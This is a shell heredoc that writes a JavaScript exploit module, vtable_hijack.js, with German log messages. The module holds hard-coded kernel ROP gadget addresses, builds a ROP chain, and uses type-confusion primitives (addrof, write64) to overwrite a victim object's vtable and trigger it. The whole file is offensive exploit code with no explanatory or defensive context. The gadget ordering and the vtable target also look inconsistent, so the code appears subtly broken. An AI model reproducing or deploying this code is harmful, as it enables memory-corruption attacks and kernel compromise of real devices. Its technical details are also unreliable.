cat << 'EOF' > vtable_hijack.js
(function(global) {
    'use strict';
    const GADGETS = { pop_rax: 0xffffffff80498da9n, pop_rbx: 0xffffffff80465641n, mov_rbx_rax: 0xffffffff8048703fn, swapgs_sysretq: 0xffffffff8045fd14n, sysent_target: 0xffffffff81093780n };
    class VTableHijacker {
        constructor(primitive, typeConfusionPrimitive) { this.p = primitive; this.tc = typeConfusionPrimitive; }
        buildRopChain() {
            const chain = [ GADGETS.pop_rax, GADGETS.swapgs_sysretq, GADGETS.pop_rbx, GADGETS.sysent_target, GADGETS.mov_rbx_rax, GADGETS.swapgs_sysretq ];
            const buf = new Uint32Array(chain.length * 2);
            for (let i = 0; i < chain.length; i++) { buf[i * 2] = Number(chain[i] & 0xFFFFFFFFn); buf[i * 2 + 1] = Number((chain[i] >> 32n) & 0xFFFFFFFFn); }
            return buf;
        }
        execute(victimObj) {
            console.log("[*] Starte VTable-Hijack...");
            const ropBuf = this.buildRopChain();
            try {
                const ropArray = new Uint32Array(ropBuf.length); ropArray.set(ropBuf);
                const ropArrayAddr = this.tc.addrof(ropArray);
                const victimAddr = this.tc.addrof(victimObj);
                const targetWriteAddr = victimAddr + 0n; // VTable offset
                this.tc.write64(targetWriteAddr, ropArrayAddr);
                console.log("[!] VTable umgebogen. Triggere...");
                victimObj.save(); 
            } catch (e) { console.error("[-] Hijack fehlgeschlagen: " + e.message); }
        }
    }
    global.VTableHijacker = VTableHijacker;
})(typeof window !== 'undefined' ? window : globalThis);
EOF
